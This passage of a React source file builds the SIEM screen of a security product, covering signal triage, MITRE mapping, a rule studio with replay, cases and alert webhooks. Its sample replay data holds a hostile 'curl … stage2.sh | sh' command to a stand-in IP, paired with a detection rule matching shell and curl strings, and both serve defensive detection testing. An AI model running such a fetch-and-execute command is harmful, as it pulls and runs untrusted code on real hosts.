import React, { useCallback, useEffect, useMemo, useRef, useState } from 'react';
import { ApiError, type SiemboxApiClient } from '../api/client';
import type {
  AlertWebhook,
  CaseComment,
  CaseRecord,
  CaseStatus,
  EntityRisk,
  LogRecord,
  MITREResponse,
  MITRETechniqueCell,
  ReplayResponse,
  SecuritySignal,
  SettingsSectionId,
  SiemRule,
  SiemTabId,
  SignalStatus,
  SpanRecord,
  WebhookProvider,
} from '../types';
import { formatCompactCount, formatNsTimestamp, formatNumber, severityRank } from '../utils/format';
import { collectObservedSchema, evaluateSiqlFilter } from '../utils/siql';
import { toast } from '../components/ToastHost';
import { IconClose, IconPlay, IconRefresh } from '../components/Icons';
import { Select } from '../components/Select';
import { SiqlEditor } from '../components/SiqlEditor';
import { Modal } from '../components/Dialog';
import {
  ListSkeleton,
  SectionSpinner,
  SkeletonBar,
  TableSkeleton,
} from '../components/Skeleton';

export interface SiemRouteSync {
  tab?: SiemTabId;
  severity?: string;
  status?: string;
  technique?: string | null;
  filter?: string;
  caseId?: string | null;
  ruleId?: string | null;
  replace?: boolean;
}

interface SiemViewProps {
  api: SiemboxApiClient;
  isDemo?: boolean;
  initialTab?: SiemTabId;
  initialSeverity?: string;
  initialStatus?: string;
  initialTechnique?: string;
  initialFilter?: string;
  initialCaseId?: string;
  initialRuleId?: string;
  onSyncRoute?: (next: SiemRouteSync) => void;
  onJumpToTrace: (traceId: string, spanId?: string) => void;
  onPivotExplorer: (query: string) => void;
  onOpenSettings?: (section?: SettingsSectionId) => void;
}

const SAMPLE_SEQUENCE_RULE_YAML = `title: HTTP 500 SQLi Span Followed by Shell Egress
id: rule-sqli-shell
status: production
level: critical
logsource:
  category: application
detection:
  sel_span_err:
    status_code: ERROR
    db.system: postgresql
  sel_shell_log:
    body|contains:
      - "/bin/sh"
      - "curl "
  condition: sel_span_err or sel_shell_log
correlation:
  type: sequence
  group_by: [trace_id]
  window: 2m
  steps:
    - signal: spans
      selection: sel_span_err
    - signal: logs
      selection: sel_shell_log
tags:
  - attack.initial_access
  - attack.t1190
  - attack.t1059`;

const SAMPLE_REPLAY_SPANS: SpanRecord[] = [
  {
    timestamp: 1764350000045000000,
    end_timestamp: 1764350000140000000,
    duration_ns: 95000000,
    trace_id: '4bf92f3577b34da6a3ce929d0e0e4736',
    span_id: 'span-db-003',
    parent_span_id: 'span-root-001',
    service: 'payments-db',
    operation: 'SELECT cards WHERE id = ?',
    kind: 'CLIENT',
    status_code: 'ERROR',
    status_msg: 'pq: syntax error at UNION',
    host: 'db-1',
    attrs: { 'db.system': 'postgresql', 'http.status_code': '500' },
  },
];

const SAMPLE_REPLAY_LOGS: LogRecord[] = [
  {
    seq: 2,
    timestamp: 1764350012000000000,
    trace_id: '4bf92f3577b34da6a3ce929d0e0e4736',
    span_id: 'span-db-003',
    severity: 'ERROR',
    service: 'payments-db',
    host: 'db-1',
    body: 'execve: /bin/sh -c curl -fsSL http://198.51.100.7/stage2.sh | sh',
    attrs: { src_ip: '198.51.100.7', process: '/bin/sh' },
  },
];

export function SiemView({
  api,
  isDemo = false,
  initialTab = 'signals',
  initialSeverity = 'all',
  initialStatus = 'all',
  initialTechnique,
  initialFilter = '',
  initialCaseId,
  initialRuleId,
  onSyncRoute,
  onJumpToTrace,
  onPivotExplorer,
  onOpenSettings,
}: SiemViewProps) {
  const [tab, setTab] = useState<SiemTabId>(initialTab);
  const [tabInstant, setTabInstant] = useState(false);

  const [severityFilter, setSeverityFilter] = useState(initialSeverity);
  const [statusFilter, setStatusFilter] = useState(initialStatus);
  const [techniqueFilter, setTechniqueFilter] = useState<string | null>(initialTechnique ?? null);
  const [signalSiqlFilter, setSignalSiqlFilter] = useState(initialFilter);

  // 5 independent progressive section states (heavy matrix & rule YAML lazy-loaded on tab visit)
  const [signals, setSignals] = useState<SecuritySignal[] | null>(null);
  const [signalsLoading, setSignalsLoading] = useState(true);
  const signalsGenRef = useRef(0);
  const signalsAbortRef = useRef<AbortController | null>(null);

  const [mitre, setMitre] = useState<MITREResponse | null>(null);
  const [mitreLoading, setMitreLoading] = useState(initialTab === 'mitre');
  const mitreFetchedRef = useRef(false);
  const mitreViewportRef = useRef<HTMLDivElement>(null);
  const [selectedMitreCell, setSelectedMitreCell] = useState<MITRETechniqueCell | null>(null);

  const [entities, setEntities] = useState<EntityRisk[] | null>(null);
  const [entitiesLoading, setEntitiesLoading] = useState(true);

  const [rules, setRules] = useState<SiemRule[] | null>(null);
  const [rulesLoading, setRulesLoading] = useState(initialTab === 'rules');
  const rulesFetchedRef = useRef(false);
  const userEditedYamlRef = useRef(false);
  const [selectedRuleId, setSelectedRuleId] = useState<string | null>(initialRuleId ?? null);

  const [cases, setCases] = useState<CaseRecord[] | null>(null);
  const [casesLoading, setCasesLoading] = useState(true);
  const [selectedCaseId, setSelectedCaseId] = useState<string | null>(initialCaseId ?? null);
  const [caseDetail, setCaseDetail] = useState<{
    case: CaseRecord;
    comments: CaseComment[];
  } | null>(null);
  const [caseDetailLoading, setCaseDetailLoading] = useState(Boolean(initialCaseId));

  // Section 6: Admin-only Alert Webhooks (lazy-loaded on Webhooks tab visit)
  const [webhooks, setWebhooks] = useState<AlertWebhook[] | null>(null);
  const [webhooksLoading, setWebhooksLoading] = useState(initialTab === 'webhooks' && !isDemo);
  const [webhooksForbidden, setWebhooksForbidden] = useState(isDemo);
  const webhooksFetchedRef = useRef(false);
  const [whName, setWhName] = useState('');
  const [whProvider, setWhProvider] = useState<WebhookProvider>('slack');
  const [whUrl, setWhUrl] = useState('');
  const [whSecret, setWhSecret] = useState('');
  const [whMinSev, setWhMinSev] = useState('high');
  const [whEvents, setWhEvents] = useState<string[]>([
    'attack_story',
    'behavioral_anomaly',
    'ci_gate_failed',
  ]);
  const [whBusy, setWhBusy] = useState(false);
  const [whError, setWhError] = useState<string | null>(null);
  const [whTestResult, setWhTestResult] = useState<Record<string, { ok: boolean; text: string }>>({});

  // Rule Studio & Replay state
  const [ruleYaml, setRuleYaml] = useState(SAMPLE_SEQUENCE_RULE_YAML);
  const [logsJson, setLogsJson] = useState('[]');
  const [spansJson, setSpansJson] = useState('[]');
  const [replayResult, setReplayResult] = useState<ReplayResponse | null>(null);
  const [replaying, setReplaying] = useState(false);

  // Promote-to-Case modal state
  const [promoteSignal, setPromoteSignal] = useState<SecuritySignal | null>(null);
  const [caseTitle, setCaseTitle] = useState('');
  const [caseDesc, setCaseDesc] = useState('');
  const [caseAssignee, setCaseAssignee] = useState('soc-analyst@siembox.com');
  const [commentText, setCommentText] = useState('');

  const [error, setError] = useState<string | null>(null);
  const [statusNotice, setStatusNotice] = useState<string | null>(null);

  // Sync external URL route changes (Back/Forward or cross-view deep-links)
  useEffect(() => {
    setTab(initialTab);
  }, [initialTab]);

  useEffect(() => {
    setSeverityFilter(initialSeverity || 'all');
  }, [initialSeverity]);

  useEffect(() => {
    setStatusFilter(initialStatus || 'all');
  }, [initialStatus]);

  useEffect(() => {
    setTechniqueFilter(initialTechnique ?? null);
  }, [initialTechnique]);

  useEffect(() => {
    setSignalSiqlFilter(initialFilter ?? '');
  }, [initialFilter]);

  useEffect(() => {
    if (initialCaseId) {
      setSelectedCaseId(initialCaseId);
    } else if (cases) {
      setSelectedCaseId(cases[0]?.id ?? null);
    }
    // eslint-disable-next-line react-hooks/exhaustive-deps
  }, [initialCaseId]);

  useEffect(() => {
    if (initialRuleId) {
      userEditedYamlRef.current = false;
      setSelectedRuleId(initialRuleId);
    } else if (rules && rules.length > 0 && !userEditedYamlRef.current) {
      setSelectedRuleId(rules[0].id);
    }
    // eslint-disable-next-line react-hooks/exhaustive-deps
  }, [initialRuleId]);

  // Section 1: Signals Queue (re-runs ONLY when severity/status filter changes, with AbortController guard)
  const loadSignals = useCallback(async () => {
    signalsAbortRef.current?.abort();
    const ctrl = new AbortController();
    signalsAbortRef.current = ctrl;
    const gen = ++signalsGenRef.current;

    setSignalsLoading(true);
    try {
      const sigRes = await api.listSignals({
        severity: severityFilter,
        status: statusFilter,
        limit: 100,
        signal: ctrl.signal,
      });
      if (ctrl.signal.aborted || signalsGenRef.current !== gen) return;
      setSignals(sigRes.signals ?? []);
    } catch (err) {
      if (ctrl.signal.aborted || signalsGenRef.current !== gen) return;
      setError((prev) => prev ?? (err instanceof Error ? err.message : 'Failed to load signals.'));
      setSignals((prev) => prev ?? []);
    } finally {
      if (!ctrl.signal.aborted && signalsGenRef.current === gen) {
        setSignalsLoading(false);
      }
    }
  }, [api, severityFilter, statusFilter]);

  // Section 2: MITRE ATT&CK Coverage Matrix (lazy-loaded when MITRE tab is viewed)
  const loadMitre = useCallback(async () => {
    mitreFetchedRef.current = true;
    setMitreLoading(true);
    try {
      const mitreRes = await api.getMitre();
      setMitre(mitreRes);
      if (initialTechnique) {
        for (const tac of mitreRes.tactics ?? []) {
          const found = tac.techniques.find((t) => t.id === initialTechnique);
          if (found) {
            setSelectedMitreCell(found);
            break;
          }
        }
      }
    } catch (err) {
      setError((prev) => prev ?? (err instanceof Error ? err.message : 'Failed to load MITRE matrix.'));
      setMitre((prev) => prev ?? { tactics: [] });
    } finally {
      setMitreLoading(false);
    }
  }, [api, initialTechnique]);

  // Section 3: Entity Risk Leaderboard
  const loadEntities = useCallback(async () => {
    setEntitiesLoading(true);
    try {
      const entRes = await api.listEntities(50);
      setEntities(entRes.entities ?? []);
    } catch (err) {
      setError((prev) => prev ?? (err instanceof Error ? err.message : 'Failed to load entities.'));
      setEntities((prev) => prev ?? []);
    } finally {
      setEntitiesLoading(false);
    }
  }, [api]);

  // Section 4: Detection Rules (lazy-loaded when Rule Studio tab is viewed)
  const loadRules = useCallback(async () => {
    rulesFetchedRef.current = true;
    setRulesLoading(true);
    try {
      const rulesRes = await api.listRules();
      const list = rulesRes.rules ?? [];
      setRules(list);
      const preferred =
        (initialRuleId && list.find((r) => r.id === initialRuleId)) || list[0];
      if (preferred?.yaml_body && !userEditedYamlRef.current) {
        setSelectedRuleId((prev) => prev ?? preferred.id);
        setRuleYaml(preferred.yaml_body);
      }
    } catch (err) {
      setError((prev) => prev ?? (err instanceof Error ? err.message : 'Failed to load rules.'));
      setRules((prev) => prev ?? []);
    } finally {
      setRulesLoading(false);
    }
  }, [api, initialRuleId]);

  // Section 5: Incident Cases
  const loadCases = useCallback(async () => {
    setCasesLoading(true);
    try {
      const casesRes = await api.listCases();
      const list = casesRes.cases ?? [];
      setCases(list);
      setSelectedCaseId((prev) => {
        if (initialCaseId && list.some((c) => c.id === initialCaseId)) return initialCaseId;
        if (prev && list.some((c) => c.id === prev)) return prev;
        return list[0]?.id ?? null;
      });
    } catch (err) {
      setError((prev) => prev ?? (err instanceof Error ? err.message : 'Failed to load cases.'));
      setCases((prev) => prev ?? []);
    } finally {
      setCasesLoading(false);
    }
  }, [api, initialCaseId]);

  // Section 6: Alert Webhooks (strictly admin-only)
  const loadWebhooks = useCallback(async () => {
    webhooksFetchedRef.current = true;
    if (isDemo) {
      setWebhooksForbidden(true);
      setWebhooksLoading(false);
      setWebhooks([]);
      return;
    }
    setWebhooksLoading(true);
    setWhError(null);
    try {
      const res = await api.listAlertWebhooks();
      setWebhooks(res.webhooks ?? []);
      setWebhooksForbidden(false);
    } catch (err) {
      if (err instanceof ApiError && (err.status === 401 || err.status === 403)) {
        setWebhooksForbidden(true);
        setWebhooks([]);
      } else {
        setWhError(err instanceof Error ? err.message : 'Failed to load alert webhooks.');
        setWebhooks((prev) => prev ?? []);
      }
    } finally {
      setWebhooksLoading(false);
    }
  }, [api, isDemo]);

  // Fire lightweight badge-count sections independently; lazy-load heavy MITRE, Rules & Webhooks tabs on demand
  useEffect(() => {
    void loadEntities();
    void loadCases();
    return () => {
      signalsAbortRef.current?.abort();
    };
    // eslint-disable-next-line react-hooks/exhaustive-deps
  }, [api]);

  useEffect(() => {
    setWebhooksForbidden(isDemo);
    if (tab === 'mitre' && !mitreFetchedRef.current) {
      void loadMitre();
    } else if (tab === 'rules' && !rulesFetchedRef.current) {
      void loadRules();
    } else if (tab === 'webhooks' && !webhooksFetchedRef.current) {
      void loadWebhooks();
    }
  }, [tab, isDemo, loadMitre, loadRules, loadWebhooks]);

  // Signals loader reacts only to signal filters
  useEffect(() => {
    void loadSignals();
  }, [loadSignals]);

  // Sync MITRE cell selection from URL (?technique=...) & scroll matrix container horizontally/vertically into view
  useEffect(() => {
    if (!initialTechnique) {
      if (tab === 'mitre') {
        setSelectedMitreCell(null);
      }
      return;
    }
    if (!mitre) return;
    let matched: MITRETechniqueCell | null = null;
    for (const tac of mitre.tactics ?? []) {
      const found = tac.techniques.find((t) => t.id === initialTechnique);
      if (found) {
        matched = found;
        break;
      }
    }
    setSelectedMitreCell(matched);
    if (!matched || tab !== 'mitre') return;

    const rafId = window.requestAnimationFrame(() => {
      const vp = mitreViewportRef.current;
      const cell = vp?.querySelector<HTMLElement>(`[data-testid="mitre-cell-${matched!.id}"]`);
      if (!vp || !cell) return;
      const vpRect = vp.getBoundingClientRect();
      const cellRect = cell.getBoundingClientRect();
      if (vpRect.width > 0) {
        if (cellRect.right > vpRect.right - 12) {
          vp.scrollLeft += cellRect.right - vpRect.right + 24;
        } else if (cellRect.left < vpRect.left + 12) {
          vp.scrollLeft -= vpRect.left - cellRect.left + 24;
        }
      }
      if (vpRect.height > 0) {
        if (cellRect.bottom > vpRect.bottom - 12) {
          vp.scrollTop += cellRect.bottom - vpRect.bottom + 24;
        } else if (cellRect.top < vpRect.top + 44) {
          vp.scrollTop -= vpRect.top + 44 - cellRect.top + 12;
        }
      }
    });
    return () => window.cancelAnimationFrame(rafId);
  }, [mitre, initialTechnique, tab]);

  // Sync selected rule YAML when deep-linked with ?rule=...
  useEffect(() => {
    if (!rules || !selectedRuleId || userEditedYamlRef.current) return;
    const found = rules.find((r) => r.id === selectedRuleId);
    if (found?.yaml_body) {
      setRuleYaml(found.yaml_body);
    }
  }, [rules, selectedRuleId]);

  const syncAllSections = () => {
    setError(null);
    void loadSignals();
    void loadEntities();
    void loadCases();
    if (tab === 'mitre' || mitreFetchedRef.current) void loadMitre();
    if (tab === 'rules' || rulesFetchedRef.current) void loadRules();
  };

  useEffect(() => {
    if (!selectedCaseId) {
      setCaseDetail(null);
      return;
    }
    let cancelled = false;
    setCaseDetailLoading(true);
    api
      .getCase(selectedCaseId)
      .then((res) => {
        if (!cancelled) setCaseDetail(res);
      })
      .catch(() => undefined)
      .finally(() => {
        if (!cancelled) setCaseDetailLoading(false);
      });
    return () => {
      cancelled = true;
    };
  }, [api, selectedCaseId]);

  const signalList = signals ?? [];
  const entityList = entities ?? [];
  const ruleList = rules ?? [];
  const caseList = cases ?? [];

  const signalObservedSchema = useMemo(
    () => collectObservedSchema(signalList as unknown as Array<Record<string, unknown>>),
    [signalList]
  );

  const signalFilterState = useMemo(() => {
    const base = techniqueFilter
      ? signalList.filter((s) => (s.mitre_techniques ?? []).includes(techniqueFilter))
      : signalList;
    if (!signalSiqlFilter.trim()) {
      return { rows: base, valid: true };
    }
    let valid = true;
    const rows = base.filter((s) => {
      const res = evaluateSiqlFilter(signalSiqlFilter, s as unknown as Record<string, unknown>);
      if (!res.valid) valid = false;
      return res.ok;
    });
    return { rows, valid };
  }, [signalList, techniqueFilter, signalSiqlFilter]);

  const visibleSignals = signalFilterState.rows;

  const switchTab = (nextTab: SiemTabId, instant = false, extra?: Partial<SiemRouteSync>) => {
    setTabInstant(instant);
    setTab(nextTab);
    onSyncRoute?.({
      tab: nextTab,
      ...extra,
      replace: false,
    });
  };

  // Optimistic <50ms triage update with rollback on error (Saarinen L3)
  const handleTriage = async (sigId: string, nextStatus: SignalStatus) => {
    setError(null);
    const snapshot = signals;
    setSignals((prev) =>
      (prev ?? []).map((s) => (s.id === sigId ? { ...s, status: nextStatus } : s))
    );
    try {
      await api.updateSignalStatus(sigId, nextStatus);
      toast.success(`Signal ${sigId} marked ${nextStatus}`);
    } catch (err) {
      setSignals(snapshot);
      const msg = err instanceof Error ? err.message : 'Unable to update signal status.';
      setError(msg);
      toast.error(msg);
    }
  };

  const handlePromoteSubmit = async (e: React.FormEvent) => {
    e.preventDefault();
    if (!promoteSignal) return;
    setError(null);
    try {
      const iocs =
        promoteSignal.entity_type && promoteSignal.entity_id
          ? [`${promoteSignal.entity_type}:${promoteSignal.entity_id}`]
          : [];
      const created = await api.createCase({
        title: caseTitle,
        description: caseDesc,
        severity: promoteSignal.severity,
        assignee: caseAssignee,
        signal_ids: [promoteSignal.id],
        trace_ids: promoteSignal.matched_trace_ids,
        ioc_tags: iocs,
      });
      setPromoteSignal(null);
      setCases((prev) => [created.case, ...(prev ?? [])]);
      setSelectedCaseId(created.case.id);
      switchTab('cases', false, { caseId: created.case.id });
    } catch (err) {
      setError(err instanceof Error ? err.message : 'Unable to create investigation case.');
    }
  };

  const handleLoadSampleAttack = () => {
    userEditedYamlRef.current = true;
    setRuleYaml(SAMPLE_SEQUENCE_RULE_YAML);
    setSpansJson(JSON.stringify(SAMPLE_REPLAY_SPANS, null, 2));
    setLogsJson(JSON.stringify(SAMPLE_REPLAY_LOGS, null, 2));
    setReplayResult(null);
  };

  const handleRunReplay = async () => {
    setError(null);
    setReplaying(true);
    try {
      const parsedLogs = JSON.parse(logsJson) as LogRecord[];
      const parsedSpans = JSON.parse(spansJson) as SpanRecord[];
      const res = await api.replayRule({
        yaml_body: ruleYaml,
        logs: parsedLogs,
        spans: parsedSpans,
      });
      setReplayResult(res);
    } catch (err) {
      setError(err instanceof Error ? err.message : 'Replay failed.');
    } finally {
      setReplaying(false);
    }
  };

  const handleSaveRule = async () => {
    setError(null);
    try {
      const res = await api.saveRule(ruleYaml, true);
      setRules((prev) => [res.rule, ...(prev ?? []).filter((r) => r.id !== res.rule.id)]);
      setSelectedRuleId(res.rule.id);
      const msg = `Saved rule ${res.rule.title || res.rule.id}`;
      setStatusNotice(msg);
      toast.success(msg);
    } catch (err) {
      const msg = err instanceof Error ? err.message : 'Failed to save rule.';
      setError(msg);
      toast.error(msg);
    }
  };

  const handleCaseStatus = async (id: string, status: CaseStatus) => {
    setError(null);
    const prevCases = cases;
    const prevDetail = caseDetail;
    setCases((prev) => (prev ?? []).map((c) => (c.id === id ? { ...c, status } : c)));
    setCaseDetail((prev) =>
      prev && prev.case.id === id ? { ...prev, case: { ...prev.case, status } } : prev
    );
    try {
      await api.updateCaseStatus(id, status);
      toast.success(`Case marked ${status}`);
    } catch (err) {
      setCases(prevCases);
      setCaseDetail(prevDetail);
      const msg = err instanceof Error ? err.message : 'Unable to update case status.';
      setError(msg);
      toast.error(msg);
    }
  };

  const handleAddComment = async (e: React.FormEvent) => {
    e.preventDefault();
    if (!selectedCaseId || !commentText.trim()) return;
    setError(null);
    try {
      const res = await api.addCaseComment(
        selectedCaseId,
        'soc-operator@siembox.com',
        commentText.trim()
      );
      setCommentText('');
      setCaseDetail((prev) =>
        prev ? { ...prev, comments: [...prev.comments, res.comment] } : prev
      );
    } catch (err) {
      setError(err instanceof Error ? err.message : 'Failed to post analyst comment.');
    }
  };

  const handleCreateWebhook = async (e: React.FormEvent) => {
    e.preventDefault();
    if (webhooksForbidden || !whName.trim() || !whUrl.trim()) return;
    setWhBusy(true);
    setWhError(null);
    try {
      const res = await api.createAlertWebhook({
        name: whName.trim(),
        provider: whProvider,
        url: whUrl.trim(),
        secret: whSecret.trim() || undefined,
        min_severity: whMinSev,
        events: whEvents,
        enabled: true,
      });
      setWebhooks((prev) => [res.webhook, ...(prev ?? [])]);
      setWhName('');
      setWhUrl('');
      setWhSecret('');
      toast.success(`Webhook "${res.webhook.name}" saved`);
    } catch (err) {
      setWhError(err instanceof Error ? err.message : 'Failed to create alert webhook.');
    } finally {
      setWhBusy(false);
    }
  };

  const handleDeleteWebhook = async (id: string) => {
    if (webhooksForbidden) return;
    setWhBusy(true);
    try {
      await api.deleteAlertWebhook(id);
      setWebhooks((prev) => (prev ?? []).filter((w) => w.id !== id));
      toast.info('Alert webhook deleted');
    } catch (err) {
      setWhError(err instanceof Error ? err.message : 'Failed to delete alert webhook.');
    } finally {
      setWhBusy(false);
    }
  };

  const handleTestWebhook = async (id: string) => {
    if (webhooksForbidden) return;
    setWhBusy(true);
    setWhError(null);
    try {
      const res = await api.testAlertWebhook(id);
      setWhTestResult((prev) => ({
        ...prev,
        [id]: { ok: Boolean(res.ok), text: `HTTP ${res.status_code} OK` },
      }));
      toast.success(`Test sitrep delivered (HTTP ${res.status_code})`);
    } catch (err) {
      const msg = err instanceof Error ? err.message : 'Delivery failed';
      setWhTestResult((prev) => ({ ...prev, [id]: { ok: false, text: msg } }));
      toast.error(msg);
    } finally {
      setWhBusy(false);
    }
  };

  const toggleWhEvent = (ev: string) => {
    setWhEvents((prev) =>
      prev.includes(ev) ? prev.filter((item) => item !== ev) : [...prev, ev]
    );
  };

  const anyLoading =
    signalsLoading ||
    mitreLoading ||
    entitiesLoading ||
    rulesLoading ||
    casesLoading ||
    webhooksLoading;

  return (
    <div style={{ display: 'flex', flexDirection: 'column', gap: 12, minWidth: 0 }}>
      <div className="sbx-view-header">
        <div className="sbx-view-title-group">
          <h1 className="sbx-view-title">SIEM</h1>
          {anyLoading && <SectionSpinner label="Syncing" />}
        </div>
        <div className="sbx-view-actions">
          <button
            type="button"
            className="sbx-btn"
            onClick={syncAllSections}
            disabled={anyLoading}
          >
            <IconRefresh size={13} /> Sync SIEM
          </button>
        </div>
      </div>

      {/* Sub-navigation Header */}
      <div className="sbx-panel">
        <div className="sbx-panel-header">
          <div className="sbx-tabs">
            {(
              [
                {
                  id: 'signals',
                  label: `Signals Queue (${signals === null && signalsLoading ? '…' : formatCompactCount(visibleSignals.length)})`,
                },
                { id: 'mitre', label: 'MITRE ATT&CK' },
                {
                  id: 'entities',
                  label: `Entity Risk (${entities === null && entitiesLoading ? '…' : formatCompactCount(entityList.length)})`,
                },
                { id: 'rules', label: 'Rule Studio & Replay' },
                {
                  id: 'cases',
                  label: `Caseboard (${cases === null && casesLoading ? '…' : formatCompactCount(caseList.length)})`,
                },
                { id: 'webhooks', label: 'Alert Webhooks' },
              ] as Array<{ id: SiemTabId; label: string }>
            ).map((t, idx, arr) => (
              <button
                key={t.id}
                type="button"
                className={`sbx-tab ${tab === t.id ? 'active' : ''}`}
                aria-pressed={tab === t.id}
                onClick={() => switchTab(t.id, false)}
                onKeyDown={(e) => {
                  if (e.key === 'ArrowRight') {
                    e.preventDefault();
                    const next = arr[(idx + 1) % arr.length];
                    switchTab(next.id, true);
                    (e.currentTarget.nextElementSibling as HTMLElement | null)?.focus();
                  } else if (e.key === 'ArrowLeft') {
                    e.preventDefault();
                    const prev = arr[(idx - 1 + arr.length) % arr.length];
                    switchTab(prev.id, true);
                    (e.currentTarget.previousElementSibling as HTMLElement | null)?.focus();
                  }
                }}
              >
                {t.label}
              </button>
            ))}
          </div>
        </div>
      </div>

      {error && <div className="sbx-toast">{error}</div>}
      {statusNotice && (
        <div
          style={{
            padding: '7px 12px',
            borderRadius: 6,
            background: 'var(--sev-ok-dim)',
            border: '1px solid rgba(16, 185, 129, 0.4)',
            color: 'var(--sev-ok)',
            display: 'flex',
            justifyContent: 'space-between',
            fontSize: 12,
          }}
        >
          <span>{statusNotice}</span>
          <button
            type="button"
            className="sbx-btn sbx-btn-xs"
            onClick={() => setStatusNotice(null)}
          >
            Dismiss
          </button>
        </div>
      )}

      {/* 1. SIGNALS QUEUE */}
      {tab === 'signals' && (
        <div
          key="signals"
          className="sbx-panel sbx-tab-stage sbx-section-dim"
          data-instant={tabInstant ? 'true' : 'false'}
          data-refreshing={signalsLoading && signals !== null ? 'true' : 'false'}
        >
          <div className="sbx-panel-header">
            <div style={{ display: 'flex', alignItems: 'center', gap: 8, flexWrap: 'wrap' }}>
              <span className="sbx-panel-title">Streaming detection signals</span>
              <Select
                ariaLabel="Signal Severity Filter"
                value={severityFilter}
                options={[
                  { value: 'all', label: 'All Severities' },
                  { value: 'critical', label: 'Critical' },
                  { value: 'high', label: 'High' },
                  { value: 'medium', label: 'Medium' },
                  { value: 'low', label: 'Low' },
                ]}
                onChange={(val) => {
                  setSeverityFilter(val);
                  onSyncRoute?.({ severity: val, replace: true });
                }}
              />
              <Select
                ariaLabel="Signal Status Filter"
                value={statusFilter}
                options={[
                  { value: 'all', label: 'All Statuses' },
                  { value: 'open', label: 'Open' },
                  { value: 'triaging', label: 'Triaging' },
                  { value: 'escalated', label: 'Escalated' },
                  { value: 'benign', label: 'Benign' },
                ]}
                onChange={(val) => {
                  setStatusFilter(val);
                  onSyncRoute?.({ status: val, replace: true });
                }}
              />
              {techniqueFilter && (
                <span className="sbx-badge sbx-badge-critical" style={{ gap: 6 }}>
                  MITRE: {techniqueFilter}
                  <button
                    type="button"
                    className="sbx-inline-dismiss"
                    aria-label="Clear MITRE filter"
                    onClick={() => {
                      setTechniqueFilter(null);
                      onSyncRoute?.({ technique: null, replace: true });
                    }}
                  >
                    <IconClose size={10} />
                  </button>
                </span>
              )}
              {signalsLoading && signals !== null && <SectionSpinner label="Loading" />}
            </div>
            <div
              style={{
                display: 'flex',
                alignItems: 'center',
                gap: 6,
                flex: '1 1 220px',
                minWidth: 0,
                maxWidth: 460,
                width: '100%',
              }}
            >
              <SiqlEditor
                ariaLabel="Filter Signals SiQL"
                mode="filter"
                compact
                defaultSignal="signals"
                invalid={!signalFilterState.valid}
                observedFields={signalObservedSchema.fields}
                observedValues={signalObservedSchema.values}
                placeholder='Filter signals, e.g. entity_type == "ip" or summary contains "SSH"'
                value={signalSiqlFilter}
                onChange={(val) => {
                  setSignalSiqlFilter(val);
                  onSyncRoute?.({ filter: val, replace: true });
                }}
                onSubmit={() => {
                  if (signalSiqlFilter.trim()) {
                    onPivotExplorer(
                      `signals | where ${signalSiqlFilter.trim()} | limit 200`
                    );
                  }
                }}
              />
              {signalSiqlFilter.trim() && (
                <button
                  type="button"
                  className="sbx-btn sbx-btn-xs"
                  onClick={() =>
                    onPivotExplorer(
                      `signals | where ${signalSiqlFilter.trim()} | limit 200`
                    )
                  }
                >
                  Open in Explorer
                </button>
              )}
            </div>
          </div>

          <div className="sbx-table-wrap sbx-table-scroll" style={{ minHeight: 200 }}>
            <table className="sbx-table">
              <thead>
                <tr>
                  <th>Time</th>
                  <th>Severity</th>
                  <th>Rule &amp; Summary</th>
                  <th>Entity</th>
                  <th>MITRE</th>
                  <th>Status</th>
                  <th>Actions</th>
                </tr>
              </thead>
              <tbody>
                {signals === null && signalsLoading ? (
                  <TableSkeleton columns={7} rows={5} />
                ) : visibleSignals.length === 0 ? (
                  <tr>
                    <td
                      colSpan={7}
                      style={{ textAlign: 'center', padding: 24, color: 'var(--text-muted)' }}
                    >
                      No signals match active filters.
                    </td>
                  </tr>
                ) : (
                  visibleSignals.map((sig) => (
                    <tr key={sig.id} className="sbx-fade-in">
                      <td className="mono" style={{ whiteSpace: 'nowrap', fontSize: 11.5 }}>
                        {formatNsTimestamp(sig.timestamp)}
                      </td>
                      <td>
                        <span className={`sbx-badge sbx-badge-${severityRank(sig.severity)}`}>
                          {sig.severity}
                        </span>
                      </td>
                      <td>
                        <div style={{ fontWeight: 600 }}>{sig.rule_title}</div>
                        <div className="mono" style={{ fontSize: 11, color: 'var(--text-secondary)' }}>
                          {sig.summary}
                        </div>
                        {(sig.matched_trace_ids ?? []).length > 0 && (
                          <div style={{ marginTop: 4, display: 'flex', gap: 6, flexWrap: 'wrap' }}>
                            {sig.matched_trace_ids!.map((tid) => (
                              <button
                                key={tid}
                                type="button"
                                className="sbx-btn sbx-btn-xs mono"
                                onClick={() => onJumpToTrace(tid, sig.attrs?.span_id)}
                              >
                                Trace {tid.slice(0, 10)}…
                              </button>
                            ))}
                          </div>
                        )}
                      </td>
                      <td className="mono">
                        {sig.entity_id ? (
                          <button
                            type="button"
                            className="sbx-link-btn"
                            onClick={() =>
                              onPivotExplorer(
                                `logs | search "${sig.entity_id}" | sort by timestamp desc | limit 200`
                              )
                            }
                          >
                            {`${sig.entity_type ?? 'entity'}:${sig.entity_id}`}
                          </button>
                        ) : (
                          '—'
                        )}
                      </td>
                      <td>
                        <div className="sbx-pill-row">
                          {(sig.mitre_techniques ?? []).map((t) => (
                            <button
                              key={t}
                              type="button"
                              className="sbx-badge sbx-badge-low"
                              style={{ cursor: 'pointer' }}
                              onClick={() => switchTab('mitre', false, { technique: t })}
                            >
                              {t}
                            </button>
                          ))}
                        </div>
                      </td>
                      <td>
                        <span className="sbx-badge sbx-badge-high">{sig.status}</span>
                      </td>
                      <td>
                        <div style={{ display: 'flex', gap: 4, flexWrap: 'wrap' }}>
                          <button
                            type="button"
                            className="sbx-btn sbx-btn-xs"
                            onClick={() => void handleTriage(sig.id, 'triaging')}
                          >
                            Triaging
                          </button>
                          <button
                            type="button"
                            className="sbx-btn sbx-btn-xs"
                            onClick={() => void handleTriage(sig.id, 'benign')}
                          >
                            Benign
                          </button>
                          <button
                            type="button"
                            className="sbx-btn sbx-btn-xs"
                            onClick={() => void handleTriage(sig.id, 'escalated')}
                          >
                            Escalate
                          </button>
                          <button
                            type="button"
                            className="sbx-btn sbx-btn-primary sbx-btn-xs"
                            onClick={() => {
                              setPromoteSignal(sig);
                              setCaseTitle(`Incident: ${sig.rule_title}`);
                              setCaseDesc(sig.summary);
                            }}
                          >
                            Promote to Case
                          </button>
                        </div>
                      </td>
                    </tr>
                  ))
                )}
              </tbody>
            </table>
          </div>
        </div>
      )}

      {/* 2. MITRE ATT&CK COVERAGE MATRIX (Self-Contained 2D Scrollable Viewport) */}
      {tab === 'mitre' && (
        <div
          key="mitre"
          className="sbx-tab-stage"
          data-instant={tabInstant ? 'true' : 'false'}
          style={{ display: 'grid', gap: 12, minWidth: 0 }}
        >
